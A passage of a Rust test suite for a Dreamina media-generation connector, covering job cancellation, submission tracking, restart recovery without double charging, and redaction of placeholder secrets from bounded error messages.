    silent
        .generate(DreaminaRequest {
            kind: "image",
            model: EDIT_UPSCALE,
            prompt: "silent rework",
            options: &json!({ "resolution": "4K" }),
            references: vec![picture],
            clips: Vec::new(),
            cancel: &cancel,
            progress: &record(&silent_seen),
        })
        .await
        .unwrap();
    let draft = json!({ "projectId": "project-1", "nodeId": "node_draft", "resolutions": ["1080p"] });
    let clips = [clip("video", "video/mp4", Some(json!({ "dreaminaDraft": draft, "durationSeconds": 5 })))];
    silent
        .generate(DreaminaRequest {
            kind: "video",
            model: EDIT_PROMOTE,
            prompt: "silent promo",
            options: &json!({ "resolution": "1080p" }),
            references: Vec::new(),
            clips: clips.to_vec(),
            cancel: &cancel,
            progress: &record(&silent_seen),
        })
        .await
        .unwrap();
    assert!(silent_seen.lock().unwrap().is_empty(), "silent provider must leave progress at 0 (indeterminate), got {:?}", *silent_seen.lock().unwrap());
}

/// Fix 4: Starting a generation with references does NOT pre-price before creating the job; uploading,
/// placing, and quoting happen ONCE inside a visible, cancellable job, and canceling before submission
/// stops cleanly without charging.
#[tokio::test]
async fn start_uploads_places_and_quotes_once_inside_a_cancellable_visible_job() {
    struct PauseOnQuote {
        inner: Arc<FakeCli>,
        quote_started: Arc<tokio::sync::Notify>,
        pause_quote: AtomicBool,
    }
    #[async_trait]
    impl DreaminaCli for PauseOnQuote {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if self.pause_quote.load(Ordering::SeqCst) && args.starts_with(&["node".to_owned(), "quote".to_owned()]) {
                self.inner.calls.lock().unwrap().push(args);
                self.quote_started.notify_one();
                if let Some(token) = cancel {
                    token.cancelled().await;
                }
                return CliReply { exit: 1, timed_out: false, body: Value::Null, output: String::new() };
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let quote_started = Arc::new(tokio::sync::Notify::new());
    let cli = Arc::new(PauseOnQuote { inner: inner.clone(), quote_started: quote_started.clone(), pause_quote: AtomicBool::new(true) });
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let generator = DreaminaTestGenerator::new(dreamina.clone());
    let jobs = MediaJobs::new(store, generator.clone(), Some(4));

    // Start returns a visible job immediately; canceling during `node quote` cancels cleanly without running.
    let started = jobs
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "cancel during quote",
            "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }))
        .await
        .unwrap();
    let id = started["id"].as_str().unwrap().to_owned();
    assert_eq!(generator.price_calls.load(Ordering::SeqCst), 0, "start must not call pre-job price()");
    assert_eq!(jobs.list().len(), 1, "job tile is visible during upload/place/quote");
    quote_started.notified().await;
    assert_eq!(jobs.cancel(&id).await, json!({ "id": id, "canceled": true }), "cancel before submission must report canceled: true");
    let canceled = settle_job(&jobs, &id).await;
    assert_eq!(canceled["status"], "canceled", "{canceled}");
    assert!(!inner.steps().contains(&"node confirm".to_owned()) && !inner.steps().contains(&"node run".to_owned()));

    // Normal run places and quotes ONCE (not twice).
    cli.pause_quote.store(false, Ordering::SeqCst);
    let calls_before = inner.calls().len();
    let started2 = jobs
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "single pass",
            "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }))
        .await
        .unwrap();
    let done = settle_job(&jobs, started2["id"].as_str().unwrap()).await;
    assert_eq!(done["status"], "done", "{done}");
    let steps_after: Vec<String> = inner.calls()[calls_before..].iter().map(|c| c.iter().take(2).cloned().collect::<Vec<_>>().join(" ")).collect();
    assert_eq!(steps_after.iter().filter(|s| *s == "node create").count(), 1, "node create runs once: {steps_after:?}");
    assert_eq!(steps_after.iter().filter(|s| *s == "node quote").count(), 1, "node quote runs once: {steps_after:?}");
    assert_eq!(generator.price_calls.load(Ordering::SeqCst), 0, "pre-job price() is never called on start");
}

/// Coordinated cancel contract: `submitted: true` is set on the job snapshot when Dreamina submits
/// a generate, rework, or promotion run, so `MediaJobs::cancel` answers `{ canceled: false, alreadySubmitted: true }`.
#[tokio::test]
async fn submitted_flag_and_cancel_already_submitted_apply_to_generate_rework_and_promotion() {
    struct HoldWait {
        inner: Arc<FakeCli>,
        wait_entered: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for HoldWait {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
                self.inner.calls.lock().unwrap().push(args);
                self.wait_entered.notify_one();
                if let Some(token) = cancel {
                    token.cancelled().await;
                }
                return CliReply { exit: 20, timed_out: false, body: Value::Null, output: String::new() };
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let wait_entered = Arc::new(tokio::sync::Notify::new());
    let cli = Arc::new(HoldWait { inner: FakeCli::new(6), wait_entered: wait_entered.clone() });
    let dreamina = stationary(cli, dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let jobs = MediaJobs::new(store.clone(), DreaminaTestGenerator::new(dreamina.clone()), Some(4));

    // Seed a video draft asset so both video rework and promotion can run through MediaJobs.
    let mut draft_meta = serde_json::Map::new();
    draft_meta.insert("dreaminaDraft".into(), json!({ "projectId": "project-1", "nodeId": "node_draft", "resolutions": ["1080p"] }));
    draft_meta.insert("durationSeconds".into(), json!(5));
    let draft_asset = store.save_asset("video", DREAMINA_LANE, "seedance_2.5_draft", "draft", json!({}), "video/mp4", b"video-bytes", draft_meta).unwrap();
    let draft_id = draft_asset["id"].as_str().unwrap().to_owned();

    let cases = [
        json!({
            "lane": DREAMINA_LANE, "kind": "image", "model": "seedream_4.5",
            "prompt": "gen", "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }),
        json!({
            "lane": DREAMINA_LANE, "kind": "video", "model": EDIT_UPSCALE,
            "prompt": "rework", "options": { "resolution": "4K" },
            "mediaReferences": [{ "assetId": draft_id, "kind": "video" }]
        }),
        json!({
            "lane": DREAMINA_LANE, "kind": "video", "model": EDIT_PROMOTE,
            "prompt": "promote", "options": { "resolution": "1080p" },
            "mediaReferences": [{ "assetId": draft_id, "kind": "video" }]
        }),
    ];

    for input in cases {
        let started = jobs.start(&input).await.unwrap();
        let id = started["id"].as_str().unwrap().to_owned();
        wait_entered.notified().await;
        let snap = jobs.get(&id).unwrap();
        assert_eq!(snap["submitted"], json!(true), "submitted flag must be set for {input}: {snap}");
        let reply = jobs.cancel(&id).await;
        assert_eq!(reply, json!({ "id": id, "canceled": false, "alreadySubmitted": true }), "cancel after submit for {input}");
        let settled = settle_job(&jobs, &id).await;
        assert_eq!(settled["status"], "failed", "{settled}");
        assert_eq!(settled["errorCode"], MEDIA_ALREADY_SUBMITTED, "{settled}");
        assert!(settled.get(JOB_ID_OPTION).is_none());
    }
}

/// Fix 6: Pre-job CLI errors (`CliReply::error_text` and wrappers like `create_canvas` / `accountError`)
/// are redacted before being capped to 500 UTF-16 code units.
#[tokio::test]
async fn pre_job_cli_errors_are_redacted_before_capping_at_500_chars() {
    let filler = "x".repeat(480);
    let reply = CliReply {
        exit: 1,
        timed_out: false,
        body: json!({
            "ok": false,
            "error": {
                "message": format!("{filler} --credit-token=tok_near_cap_999"),
                "diagnostics": [
                    { "detail": format!("{} Cookie: sid=secret_after_cap", "y".repeat(300)) }
                ]
            }
        }),
        output: String::new(),
    };
    let text = reply.error_text();
    assert!(
        text.encode_utf16().count() <= MAX_ERROR_CHARS,
        "error_text must be bounded to {MAX_ERROR_CHARS} UTF-16 chars, got {}",
        text.encode_utf16().count()
    );
    assert!(!text.contains("tok_near_cap_999"), "secret straddling the cap must be redacted before slicing: {text}");
    assert!(!text.contains("secret_after_cap"), "{text}");

    let raw_reply = CliReply { exit: 1, timed_out: false, body: Value::Null, output: format!("{} Authorization: Bearer secret_raw_jwt", "z".repeat(470)) };
    let raw_text = raw_reply.error_text();
    assert!(raw_text.encode_utf16().count() <= MAX_ERROR_CHARS);
    assert!(!raw_text.contains("secret_raw_jwt"), "raw output must be redacted before slicing: {raw_text}");

    // Wrapper errors (e.g. accountError in status()) stay bounded to 500 chars too.
    struct VerboseErrorCli(Arc<FakeCli>);
    #[async_trait]
    impl DreaminaCli for VerboseErrorCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.0.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["auth".to_owned(), "account".to_owned()]) {
                return CliReply { exit: 1, timed_out: false, body: json!({ "ok": false, "error": { "message": "e".repeat(900) } }), output: String::new() };
            }
            self.0.run(args, timeout, cancel).await
        }
    }
    let dir = tempfile::tempdir().unwrap();
    let dreamina = stationary(Arc::new(VerboseErrorCli(FakeCli::new(6))), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let status = dreamina.status().await;
    let account_err = status["accountError"].as_str().unwrap();
    assert!(
        account_err.encode_utf16().count() <= MAX_ERROR_CHARS,
        "accountError must stay bounded to {MAX_ERROR_CHARS}, got {}",
        account_err.encode_utf16().count()
    );

    // ProcessCli::install error formatting bounds the entire message including its prefix and redacts secrets.
    let install_err = format_install_error(1, "", &format!("{} --credit-token=tok_inst_999", "e".repeat(600)), "");
    assert!(install_err.starts_with("The Dreamina CLI installer did not finish (exit 1): "), "{install_err}");
    assert!(
        install_err.encode_utf16().count() <= MAX_ERROR_CHARS,
        "install error must stay bounded to {MAX_ERROR_CHARS}, got {}",
        install_err.encode_utf16().count()
    );
    assert!(!install_err.contains("tok_inst_999"), "{install_err}");
}

/// Review fix 1: Device sign-in keeps the 10-minute `--timeout=10m` / 11-minute process budget while
/// `operation wait` queries once within a 90s process budget.
#[tokio::test]
async fn sign_in_wait_uses_ten_minute_timeout_while_operation_wait_uses_short_window() {
    struct RecordTimeoutsCli {
        inner: Arc<FakeCli>,
        recorded: Mutex<Vec<(String, Vec<String>, Duration)>>,
        auth_wait_seen: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for RecordTimeoutsCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            let step = args.iter().take(2).cloned().collect::<Vec<_>>().join(" ");
            self.recorded.lock().unwrap().push((step.clone(), args.clone(), timeout));
            if step == "auth wait" {
                self.auth_wait_seen.notify_one();
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    inner.signed_in.store(false, Ordering::SeqCst);
    let auth_wait_seen = Arc::new(tokio::sync::Notify::new());
    let cli = Arc::new(RecordTimeoutsCli { inner, recorded: Mutex::default(), auth_wait_seen: auth_wait_seen.clone() });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);

    dreamina.set(&json!({ "connected": true })).await.unwrap();
    tokio::time::timeout(mixdog_testkit::HANG_LIMIT, auth_wait_seen.notified()).await.expect("auth wait called");
    // Wait briefly until `mark_connected` finishes so we can run a generation on the same connector.
    tokio::time::timeout(mixdog_testkit::HANG_LIMIT, async {
        while !dreamina.connected().await {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("sign-in completed");

    generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "2K" })).await.unwrap();
    let recorded = cli.recorded.lock().unwrap().clone();
    let (_, auth_args, auth_timeout) = recorded.iter().find(|(step, _, _)| step == "auth wait").expect("auth wait recorded");
    assert_eq!(value_of(auth_args, "--timeout"), "10m", "auth wait must keep 10m window: {auth_args:?}");
    assert_eq!(*auth_timeout, Duration::from_secs(11 * 60), "auth wait process budget must be 11m");
    let (_, op_args, op_timeout) = recorded.iter().find(|(step, _, _)| step == "operation wait").expect("operation wait recorded");
    assert_eq!(value_of(op_args, "--timeout"), "0", "operation wait queries once: {op_args:?}");
    assert_eq!(*op_timeout, Duration::from_secs(90), "operation wait process budget must be 90s");
}

/// Review fix 3 & 4: When `try_mark_submitted` sees cancellation before submission is finalized,
/// Dreamina rolls back submission tracking and never invokes `node run`, `node upscale`, or `node promote`.
#[tokio::test]
async fn cancel_during_submission_persist_rolls_back_before_cli_run_for_all_paths() {
    struct CancelBeforeMark {
        cancel: CancellationToken,
        attempts: Arc<Mutex<Vec<bool>>>,
    }
    impl SubmissionHook for CancelBeforeMark {
        fn try_mark_submitted(&self) -> bool {
            self.cancel.cancel();
            let marked = !self.cancel.is_cancelled();
            self.attempts.lock().unwrap().push(marked);
            marked
        }
        fn clear_submitted(&self) {}
    }

    let (_dir, cli, dreamina) = connected(6).await;
    let draft = json!({ "projectId": "project-1", "nodeId": "node_draft", "resolutions": ["1080p"] });
    let picture = finished_image().await;
    let video_draft = [clip("video", "video/mp4", Some(json!({ "dreaminaDraft": draft, "durationSeconds": 5 })))];

    for (case_name, kind, model, mut options, refs, clips, expect_delete) in [
        ("node", "image", "seedream_4.5", json!({ "aspectRatio": "1:1", "resolution": "2K" }), Vec::new(), Vec::new(), true),
        ("rework", "image", EDIT_UPSCALE, json!({ "resolution": "4K" }), vec![picture], Vec::new(), true),
        ("promotion", "video", EDIT_PROMOTE, json!({ "resolution": "1080p" }), Vec::new(), video_draft.to_vec(), false),
    ] {
        let job_id = format!("race-job-{case_name}");
        options[JOB_ID_OPTION] = json!(job_id);
        let cancel = CancellationToken::new();
        let attempts = Arc::new(Mutex::new(Vec::<bool>::new()));
        let _guard = register_submitted_hook(&job_id, Arc::new(CancelBeforeMark { cancel: cancel.clone(), attempts: attempts.clone() }));
        let calls_before = cli.calls().len();
        let deleted_before = deleted_nodes(&cli).len();
        let err = dreamina
            .generate(DreaminaRequest { kind, model, prompt: "race", options: &options, references: refs, clips, cancel: &cancel, progress: &|_| {} })
            .await
            .unwrap_err();
        assert_eq!(err.code.as_deref(), Some("MEDIA_CANCELED"), "{case_name}: {err:?}");
        assert_eq!(*attempts.lock().unwrap(), vec![false], "{case_name} must atomically refuse submission when cancelled");
        assert!(dreamina.pending_submissions().await.is_empty(), "{case_name} must remove persisted submission");
        let new_steps: Vec<String> = cli.calls()[calls_before..].iter().map(|c| c.iter().take(2).cloned().collect::<Vec<_>>().join(" ")).collect();
        assert!(
            !new_steps.iter().any(|step| matches!(step.as_str(), "node run" | "node upscale" | "node promote")),
            "{case_name} must not submit to CLI after cancel: {new_steps:?}"
        );
        if expect_delete {
            assert_eq!(deleted_nodes(&cli).len(), deleted_before + 1, "{case_name} must discard its unrun node");
        } else {
            assert_eq!(deleted_nodes(&cli).len(), deleted_before, "promotion must keep the user's draft node");
        }
    }
}

/// Review fix 4: Cancelling a restart-recovered job before `resume` starts settles as `failed`
/// (`MEDIA_ALREADY_SUBMITTED`) with the canvas location (never `canceled`); a cancel while a cutout is under way
/// hands over the picture with its background, saying the removal was canceled.
#[tokio::test]
async fn cancelling_recovered_job_before_resume_and_cutout_failure_report_canvas_location() {
    struct HoldWait {
        inner: Arc<FakeCli>,
        wait_started: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for HoldWait {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
                self.wait_started.notify_one();
                std::future::pending::<()>().await;
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let wait_started = Arc::new(tokio::sync::Notify::new());
    let dreamina = stationary(Arc::new(HoldWait { inner: FakeCli::new(6), wait_started: wait_started.clone() }), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let jobs = MediaJobs::new(store, DreaminaTestGenerator::new(dreamina), Some(4));
    let started = jobs
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "cancel before resume",
            "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }))
        .await
        .unwrap();
    let job_id = started["id"].as_str().unwrap().to_owned();
    wait_started.notified().await;
    let sub = read_submissions(&dir.path().join("media")).get(&job_id).cloned().unwrap();

    // Restart and cancel immediately before the spawned `resume` task executes `run_inner`.
    let restarted_cli = FakeCli::new(6);
    let restarted_dreamina = stationary(restarted_cli.clone(), dir.path(), io);
    let restarted_store = Arc::new(MediaStore::new(dir.path(), io));
    let restarted_jobs = MediaJobs::new(restarted_store, DreaminaTestGenerator::new(restarted_dreamina), Some(4));
    assert_eq!(restarted_jobs.cancel(&job_id).await, json!({ "id": job_id, "canceled": false, "alreadySubmitted": true }));
    let settled = settle_job(&restarted_jobs, &job_id).await;
    assert_eq!(settled["status"], "failed", "recovered job cancelled before resume must stay failed: {settled}");
    assert_eq!(settled["errorCode"], MEDIA_ALREADY_SUBMITTED, "{settled}");
    let err_msg = settled["error"].as_str().unwrap();
    assert!(err_msg.contains("https://dreamina.example/canvas") && err_msg.contains(&sub.project_id) && err_msg.contains(&sub.node_id), "{err_msg}");
    assert!(!restarted_cli.steps().contains(&"operation wait".to_owned()), "cancelled resume should not spawn operation wait");

    // A cancel while the cutout is under way hands over the picture with its background, saying so.
    struct CancelOnCutout {
        inner: Arc<FakeCli>,
        cancel: CancellationToken,
    }
    #[async_trait]
    impl DreaminaCli for CancelOnCutout {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["node".to_owned(), "cutout".to_owned()]) {
                self.cancel.cancel();
            }
            self.inner.run(args, timeout, cancel).await
        }
    }
    let dir2 = tempfile::tempdir().unwrap();
    let cancel = CancellationToken::new();
    let inner2 = FakeCli::new(6);
    let dreamina2 = stationary(Arc::new(CancelOnCutout { inner: inner2.clone(), cancel: cancel.clone() }), dir2.path(), io);
    dreamina2.set(&json!({ "connected": true })).await.unwrap();
    let media = dreamina2
        .generate(DreaminaRequest {
            kind: "image",
            model: "seedream_4.5",
            prompt: "transparent cutout",
            options: &json!({ "aspectRatio": "1:1", "resolution": "2K", "background": "transparent" }),
            references: Vec::new(),
            clips: Vec::new(),
            cancel: &cancel,
            progress: &|_| {},
        })
        .await
        .expect("the picture as made is handed over");
    let warning = media.outputs[0].meta.get("warning").and_then(Value::as_str).unwrap_or_default();
    assert!(warning.contains("not transparent") && warning.contains("canceled while its removal was under way"), "{warning}");
}

/// Defect 1: Local save failure keeps the remote canvas node and recovery records alive with canvas location,
/// and startup recovery resumes a partially saved multi-output bundle to save only the missing outputs before deleting the node.
#[tokio::test]
async fn save_failure_preserves_canvas_node_and_partial_bundle_recovers_remaining_outputs_without_duplicates() {
    struct MultiWaitCli {
        inner: Arc<FakeCli>,
        count: usize,
    }
    #[async_trait]
    impl DreaminaCli for MultiWaitCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
                self.inner.calls.lock().unwrap().push(args);
                let resources: Vec<Value> = (1..=self.count).map(|n| json!({ "resourceId": format!("resource-{n}"), "state": "succeeded" })).collect();
                return ok(json!({ "state": "succeeded", "resources": resources }));
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let seq = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let marks = super::store::Marks {
        now: Arc::new(|| 1_000),
        id: {
            let seq = seq.clone();
            Arc::new(move || format!("id-{}", seq.fetch_add(1, Ordering::SeqCst)))
        },
    };
    let store = Arc::new(MediaStore::with_marks(dir.path(), io, marks));
    // id-0 = job, id-1 = output 0 (succeeds), id-2 = output 1 (blocked by non-empty directory).
    let date = mixdog_js::time::local_fields(1_000.0).unwrap();
    let date_dir = format!("{}-{:02}-{:02}", date.year, date.month, date.day);
    let blocker = dir.path().join("media/assets/images/dreamina/seedream_4.5").join(date_dir).join("id-2.png");
    std::fs::create_dir_all(&blocker).unwrap();
    std::fs::write(blocker.join("keep"), b"block").unwrap();

    let cli = FakeCli::new(12);
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(store.clone(), DreaminaTestGenerator::new(dreamina.clone()), Some(4));

    let started = jobs
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "two cats",
            "options": { "aspectRatio": "1:1", "resolution": "2K", "count": 2 }
        }))
        .await
        .unwrap();
    let job_id = started["id"].as_str().unwrap().to_owned();
    let failed = settle_job(&jobs, &job_id).await;
    assert_eq!(failed["status"], "failed", "{failed}");
    assert_eq!(failed["assetId"], "id-1", "{failed}");
    assert_eq!(failed["assetIds"], json!(["id-1"]), "{failed}");
    let created_call = cli.call_of("node create");
    let created_node = value_of(&created_call, "--node-id").to_owned();
    let err = failed["error"].as_str().unwrap();
    assert!(
        err.contains("https://dreamina.example/canvas") && err.contains("project-1") && err.contains(&created_node),
        "save failure must include canvas location: {err}"
    );
    assert!(deleted_nodes(&cli).is_empty(), "remote canvas node must stay alive when local save fails");
    assert!(dreamina.pending_submissions().await.contains_key(&job_id), "submission record must survive save failure");

    // Clear the blocker and restart: MediaJobs::build must NOT skip the partially saved 2-output bundle.
    std::fs::remove_dir_all(&blocker).unwrap();
    let restarted_inner = FakeCli::new(12);
    let restarted_dreamina = stationary(Arc::new(MultiWaitCli { inner: restarted_inner.clone(), count: 2 }), dir.path(), io);
    let soon_after = Marks { now: Arc::new(|| 2_000), ..Marks::default() };
    let restarted_store = Arc::new(MediaStore::with_marks(dir.path(), io, soon_after));
    let restarted_jobs = MediaJobs::new(restarted_store.clone(), DreaminaTestGenerator::new(restarted_dreamina.clone()), Some(4));
    let recovered = settle_job(&restarted_jobs, &job_id).await;
    assert_eq!(recovered["status"], "done", "{recovered}");
    let asset_ids = recovered["assetIds"].as_array().unwrap();
    assert_eq!(asset_ids.len(), 2, "all 2 outputs must be reported: {recovered}");
    assert_eq!(asset_ids[0], "id-1", "already-saved output 0 must be reused without duplicate save");
    assert_eq!(restarted_store.assets_of_job(&job_id).unwrap().len(), 2, "must not duplicate already-saved outputs");
    assert!(!restarted_inner.steps().contains(&"node run".to_owned()), "recovery must not re-run generation");
    assert!(restarted_dreamina.pending_submissions().await.is_empty(), "submission record cleared once all outputs save");
    let mut deleted = restarted_inner.deleted.subscribe();
    tokio::time::timeout(Duration::from_secs(10), deleted.wait_for(|nodes| !nodes.is_empty())).await.expect("its node comes off").unwrap();
    assert_eq!(deleted_nodes(&restarted_inner), vec![created_node], "remote canvas node is deleted only after all outputs save");
}

/// A job whose results are saved settles at once and gives its slot to the next job; its nodes come off the canvas
/// after it has settled, so a deletion that does not end keeps neither waiting.
#[tokio::test]
async fn a_saved_job_settles_before_its_nodes_come_off_the_canvas() {
    let (dir, cli, dreamina) = connected(6).await;
    cli.deletions.send_replace(false);
    let store = Arc::new(MediaStore::new(dir.path(), mixdog_rt::testing::tokens().durability_io));
    let jobs = MediaJobs::new(store.clone(), DreaminaTestGenerator::new(dreamina.clone()), Some(1));
    let request = json!({
        "lane": DREAMINA_LANE,
        "kind": "image",
        "model": "seedream_4.5",
        "prompt": "a paper boat",
        "options": { "aspectRatio": "1:1", "resolution": "2K" }
    });
    let first = jobs.start(&request).await.unwrap()["id"].as_str().unwrap().to_owned();
    let next = jobs.start(&request).await.unwrap()["id"].as_str().unwrap().to_owned();
    for id in [&first, &next] {
        let done = settle_job(&jobs, id).await;
        assert_eq!(done["status"], "done", "{done}");
        assert_eq!(store.assets_of_job(id).unwrap().len(), 1);
        assert!(!dreamina.pending_submissions().await.contains_key(id), "its run is no longer journaled");
    }
    assert!(deleted_nodes(&cli).is_empty(), "no deletion has ended yet");
    let created: Vec<String> = cli
        .calls()
        .iter()
        .filter(|call| call.starts_with(&["node".to_owned(), "create".to_owned()]))
        .map(|call| value_of(call, "--node-id").to_owned())
        .collect();
    assert_eq!(created.len(), 2);
    let mut deleted = cli.deleted.subscribe();
    cli.deletions.send_replace(true);
    tokio::time::timeout(Duration::from_secs(10), deleted.wait_for(|nodes| created.iter().all(|node| nodes.contains(node))))
        .await
        .expect("its nodes come off once deletions go through")
        .unwrap();
}

/// Defect 2: Transparent image cutout persists its submission identity BEFORE `node cutout image` runs,
/// and restart recovery resumes the persisted cutout submitId instead of submitting a second paid cutout.
#[tokio::test]
async fn transparent_cutout_persists_before_cli_run_and_resumes_without_double_charging() {
    struct HoldSecondWaitCli {
        inner: Arc<FakeCli>,
        waits: std::sync::atomic::AtomicUsize,
        cutout_wait_started: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for HoldSecondWaitCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) && self.waits.fetch_add(1, Ordering::SeqCst) == 1 {
                self.inner.calls.lock().unwrap().push(args);
                self.cutout_wait_started.notify_one();
                return std::future::pending().await;
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let first_inner = FakeCli::new(6);
    let cutout_wait_started = Arc::new(tokio::sync::Notify::new());
    let dreamina = stationary(
        Arc::new(HoldSecondWaitCli {
            inner: first_inner.clone(),
            waits: std::sync::atomic::AtomicUsize::new(0),
            cutout_wait_started: cutout_wait_started.clone(),
        }),
        dir.path(),
        io,
    );
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let jobs = MediaJobs::new(store, DreaminaTestGenerator::new(dreamina.clone()), Some(4));

    let started = jobs
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "transparent fox",
            "options": { "aspectRatio": "1:1", "resolution": "2K", "background": "transparent" }
        }))
        .await
        .unwrap();
    let job_id = started["id"].as_str().unwrap().to_owned();
    cutout_wait_started.notified().await;

    let cutout_call = first_inner.call_of("node cutout");
    let cutout_submit_id = value_of(&cutout_call, "--submit-id").to_owned();
    let cutout_node_id = value_of(&cutout_call, "--node-id").to_owned();
    let sub = dreamina.pending_submissions().await.remove(&job_id).expect("submission persisted");
    assert_eq!(sub.cutouts.len(), 1, "cutout submission must be journaled before waiting: {sub:?}");
    assert_eq!(sub.cutouts[0].submit_id, cutout_submit_id);
    assert_eq!(sub.cutouts[0].node_id, cutout_node_id);
    assert_eq!(sub.cutouts[0].output_node_id.as_deref(), Some("node_output"));

    // Restart: recovery must observe BOTH parent and cutout submitIds and NEVER run `node cutout` again.
    let restarted_cli = FakeCli::new(6);
    let restarted_dreamina = stationary(restarted_cli.clone(), dir.path(), io);
    let restarted_store = Arc::new(MediaStore::new(dir.path(), io));
    let restarted_jobs = MediaJobs::new(restarted_store.clone(), DreaminaTestGenerator::new(restarted_dreamina.clone()), Some(4));
    let done = settle_job(&restarted_jobs, &job_id).await;
    assert_eq!(done["status"], "done", "{done}");
    assert!(!restarted_cli.steps().contains(&"node run".to_owned()), "must not re-submit parent generation");
    assert!(!restarted_cli.steps().contains(&"node cutout".to_owned()), "must not double-charge cutout on restart");
    let waited_ids: Vec<String> =
        restarted_cli.calls().into_iter().filter(|c| c.starts_with(&["operation".to_owned(), "wait".to_owned()])).filter_map(|c| c.get(2).cloned()).collect();
    assert_eq!(waited_ids, vec![sub.submit_id.clone(), cutout_submit_id], "must observe parent and persisted cutout submit IDs");
    let mut deleted = restarted_cli.deleted.subscribe();
    tokio::time::timeout(Duration::from_secs(10), deleted.wait_for(|nodes| nodes.len() == 3)).await.expect("its nodes come off").unwrap();
    assert_eq!(
        deleted_nodes(&restarted_cli),
        vec![cutout_node_id, "node_output".to_owned(), sub.node_id],
        "cutout and parent canvas nodes are deleted only after local save succeeds"
    );
    assert!(restarted_dreamina.pending_submissions().await.is_empty());
}

/// Defect 3: Journal write errors abort before spending credits (both `Dreamina::record_submission` and
/// `MediaJobs::persist_job`), and a live `download_all` failure after submission keeps the canvas node alive and
/// includes `submission_location`. An `operation wait` error is asked again instead: see
